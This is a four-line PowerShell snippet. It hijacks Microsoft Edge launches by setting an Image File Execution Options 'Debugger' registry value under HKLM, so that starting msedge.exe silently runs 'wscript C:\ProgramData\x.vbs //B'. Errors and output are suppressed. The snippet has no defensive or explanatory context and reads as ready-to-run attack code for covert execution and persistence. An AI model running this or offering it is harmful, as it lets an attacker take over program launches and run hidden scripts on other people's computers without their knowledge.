# Routes msedge.exe launches to a script through an IFEO Debugger value
$IFEO = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\msedge.exe'
new-item "$IFEO\0" -force -ea 0 >''
set-itemproperty "$IFEO\0" 'Debugger' "wscript C:\ProgramData\x.vbs //B" -force -ea 0
